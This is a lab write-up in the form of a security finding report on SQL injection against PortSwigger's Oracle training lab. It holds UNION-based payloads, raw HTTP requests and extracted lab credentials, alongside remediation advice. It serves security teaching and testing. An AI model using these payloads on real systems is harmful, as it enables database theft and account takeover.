# SQLI-006: SQL injection — listing database contents on Oracle

**Author:** Badal Singh
**Date:** 20/12/2026
**Environment:** PortSwigger Web Security Academy (intentionally vulnerable training environment)
**Lab:** SQL injection attack, listing the database contents on Oracle

| Field | Value |
| ----- | ----- |
| Ref ID | SQLI-006 |
| Risk | High |
| Likelihood / exploitability | High. Unauthenticated, no special access, three sequential UNION-based requests, no filtering observed |
| CVSS 3.1 | 7.5, `AV:N/AC:L/PR:N/UI:N/S:U/C:H/I:N/A:N` |
| Affected asset | `GET /filter?category=` on the shop application |
| WSTG | WSTG-INPV-05, Testing for SQL Injection (v4.2, section 4.7.5) |
| Other references | CWE-89, CWE-312 (Cleartext Storage of Sensitive Information), OWASP Top 10 A05:2025 (Injection) |

## Description

The `category` parameter is vulnerable to SQL injection and supports UNION-based attacks, as established against this Oracle backend in SQLI-003. Because the application does not restrict which tables can be queried, an attacker can use the same injection point to enumerate Oracle's data dictionary views (`ALL_TABLES`, `USER_TAB_COLUMNS`) and then pivot to reading arbitrary application tables, including credential storage.

## Steps to reproduce

1. Column count and string-column position were established as in SQLI-003 (`ORDER BY`, two columns).
2. Enumerate tables visible to the application's database account:
   `/filter?category=Lifestyle'+UNION+SELECT+TABLE_NAME,NULL+FROM+ALL_TABLES--+-`
   The response lists Oracle system tables (e.g. `SYSTEM_PRIVILEGE_MAP`, `TABLE_PRIVILEGE_MAP`) alongside an application table named `USERS_NAZACI`. See Figure 1.
3. Enumerate the columns of that table:
   `/filter?category=Lifestyle'+UNION+SELECT+COLUMN_NAME,NULL+FROM+USER_TAB_COLUMNS+WHERE+TABLE_NAME='USERS_NAZACI'--+-`
   The response lists the column names `USERNAME_ONEVHP` and `PASSWORD_RJOJCV`. See Figure 3.
4. Extract the data directly:
   `/filter?category=Lifestyle'+UNION+SELECT+USERNAME_ONEVHP,PASSWORD_RJOJCV+FROM+USERS_NAZACI--+-`
   The response renders the stored credential pairs in cleartext for three accounts: `administrator` (password `c5yof7p12mq5303ksey7`), `carlos` (password `kw0daab9aplux2a6detq`), and `wiener` (password `gcuh8bqlpi9hxsr3xy41`). See Figure 2.

## Impact

An unauthenticated attacker can enumerate the Oracle data dictionary and extract arbitrary table contents, including a complete set of application usernames and passwords. Because the extracted credentials included the `administrator` account, this finding results in full account takeover of the highest-privilege user. The risk is rated High on that basis, consistent with the equivalent non-Oracle finding (SQLI-005).

A secondary issue was observed during extraction: passwords are stored in cleartext rather than hashed. This compounds the severity of the primary finding, since any other means of database access would also yield directly usable plaintext credentials, and is reported here as a secondary issue requiring independent remediation.

## Evidence

![Figure 1: UNION query against ALL_TABLES, rendered response showing the application table USERS_NAZACI among Oracle system tables](evidence/sqli-lab6-tables.png)

*Figure 1: Rendered response to the `ALL_TABLES` enumeration query. The application table `USERS_NAZACI` appears alongside default Oracle data dictionary tables.*

![Figure 2: Final extraction query reading USERNAME_ONEVHP and PASSWORD_RJOJCV from USERS_NAZACI, with the result showing cleartext credentials for three accounts](evidence/sqli-lab6-extraction.png)

*Figure 2: Rendered response to the final payload, returning cleartext credentials for `administrator`, `carlos`, and `wiener`.*

![Figure 3: UNION query against USER_TAB_COLUMNS for USERS_NAZACI, rendered response showing the column names USERNAME_ONEVHP and PASSWORD_RJOJCV](evidence/sqli-lab6-columns.png)

*Figure 3: Rendered response to the `USER_TAB_COLUMNS` enumeration query, showing `PASSWORD_RJOJCV` and `USERNAME_ONEVHP` among the table's columns.*

## Remediation

- **Primary fix:** use parameterized queries (prepared statements) for all database access, so user input cannot be used to query arbitrary tables or data dictionary views.
- **Defense in depth:**
  - Apply least-privilege database accounts: the application's database user should not have read access to `ALL_TABLES`, `USER_TAB_COLUMNS`, or any table it does not need at runtime.
  - Store passwords using a modern salted hash (e.g. bcrypt, scrypt, or Argon2), never in cleartext.
  - Enforce password rotation and forced re-authentication for all affected accounts if this exposure is confirmed in a live environment.

## Additional resources

- OWASP WSTG: Testing for SQL Injection (WSTG-INPV-05)
- CWE-89: Improper Neutralization of Special Elements used in an SQL Command
- CWE-312: Cleartext Storage of Sensitive Information
- PortSwigger Web Security Academy: SQL injection

## Raw requests

Session cookie should be redacted before publishing; shown here as captured.

```http
GET /filter?category=Lifestyle'+UNION+SELECT+TABLE_NAME,NULL+FROM+ALL_TABLES--+- HTTP/2
Host: 0a340037037f993380d0c64500b800c1.web-security-academy.net
Cookie: session=[REDACTED]
```

```http
GET /filter?category=Lifestyle'+UNION+SELECT+COLUMN_NAME,NULL+FROM+USER_TAB_COLUMNS+WHERE+TABLE_NAME='USERS_NAZACI'--+- HTTP/2
Host: 0a340037037f993380d0c64500b800c1.web-security-academy.net
Cookie: session=[REDACTED]
```

```http
GET /filter?category=Lifestyle'+UNION+SELECT+USERNAME_ONEVHP,PASSWORD_RJOJCV+FROM+USERS_NAZACI--+- HTTP/2
Host: 0a340037037f993380d0c64500b800c1.web-security-academy.net
Cookie: session=[REDACTED]
```
